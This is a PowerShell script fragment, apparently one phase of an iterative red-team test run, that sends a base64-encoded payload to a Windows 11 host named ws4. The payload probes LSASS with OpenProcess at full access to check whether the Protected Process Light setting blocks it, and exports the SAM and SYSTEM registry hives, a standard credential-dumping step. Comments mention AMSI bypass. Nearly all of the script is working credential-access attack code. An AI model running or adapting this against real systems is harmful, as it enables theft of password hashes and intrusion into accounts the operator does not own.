# On ws4 Win11, LSASS PPL=0x41 blocks access, but we test crash behavior
########################################################################
Write-Output "`n=== PHASE 9: WS4 CRED TEST ==="

$ws4CredB64 = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_CRED ==="
Write-Output "HOST=$env:COMPUTERNAME"

# ws4 has RT=True — does Add-Type crash WITHOUT AMSI bypass?
Write-Output "TEST: Add-Type with DllImport WITHOUT AMSI bypass"
Write-Output "BEFORE_ADDTYPE=TRUE PID=$PID"
$csCode = "using System; using System.Runtime.InteropServices; public class WS4C { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int pid); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); }"
try {
    Add-Type -TypeDefinition $csCode -ErrorAction Stop
    Write-Output "ADDTYPE=SUCCESS (no crash on Win11!)"

    # Since it didn't crash, test LSASS access
    $lsass = Get-Process lsass -ErrorAction SilentlyContinue
    $h = [WS4C]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
    if ($h -ne [IntPtr]::Zero) {
        Write-Output "LSASS_ALL=OK (unexpected — PPL bypass!)"
        [WS4C]::CloseHandle($h) | Out-Null
    } else {
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        Write-Output "LSASS_ALL=DENIED err=$err (PPL=0x41 confirmed)"
    }

    # Test QUERY_LIMITED
    $hq = [WS4C]::OpenProcess(0x1000, $false, $lsass.Id)
    if ($hq -ne [IntPtr]::Zero) {
        Write-Output "LSASS_QLIM=OK"
        [WS4C]::CloseHandle($hq) | Out-Null
    } else {
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        Write-Output "LSASS_QLIM=DENIED err=$err"
    }
} catch {
    Write-Output "ADDTYPE=FAILED ($($_.Exception.Message))"
}

# Hive export (should work even with PPL)
$td = "$env:TEMP\iter9ws4"
New-Item $td -ItemType Directory -Force | Out-Null
$samRes = reg save HKLM\SAM "$td\SAM" /y 2>&1
$samOK = Test-Path "$td\SAM"
$samSz = if ($samOK) { (Get-Item "$td\SAM").Length } else { 0 }
Write-Output "SAM: OK=$samOK SIZE=$samSz"

$sysRes = reg save HKLM\SYSTEM "$td\SYSTEM" /y 2>&1
$sysOK = Test-Path "$td\SYSTEM"
$sysSz = if ($sysOK) { (Get-Item "$td\SYSTEM").Length } else { 0 }
Write-Output "SYSTEM: OK=$sysOK SIZE=$sysSz"

Remove-Item $td -Recurse -Force -ErrorAction SilentlyContinue
Write-Output "=== WS4_CRED_DONE ==="
'@
$b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($ws4CredB64))
Run-Test $ws4 "ws4" "WS4_CRED" $b64 "iter9_ws4_cred" 240

########################################################################
# SAVE RESULTS
########################################################################
Write-Output "`n=== SAVING RESULTS ==="
$elapsed = ((Get-Date) - $startTime).TotalMinutes
Write-Output "Total time: $([math]::Round($elapsed, 1)) minutes"
Write-Output "Total tests: $($results.Count)"
$passed = ($results.Values | Where-Object { $_.Status -eq 'SUCCESS' }).Count
$failed = ($results.Values | Where-Object { $_.Status -ne 'SUCCESS' }).Count
Write-Output "PASSED: $passed  FAILED: $failed"

$results | ConvertTo-Json -Depth 5 | Out-File "C:\Users\akefa\.claude\plans\iter10_iter9_results.txt" -Force
Write-Output "Results saved to iter10_iter9_results.txt"

Write-Output "`n=== ITER9 COMPLETE ==="
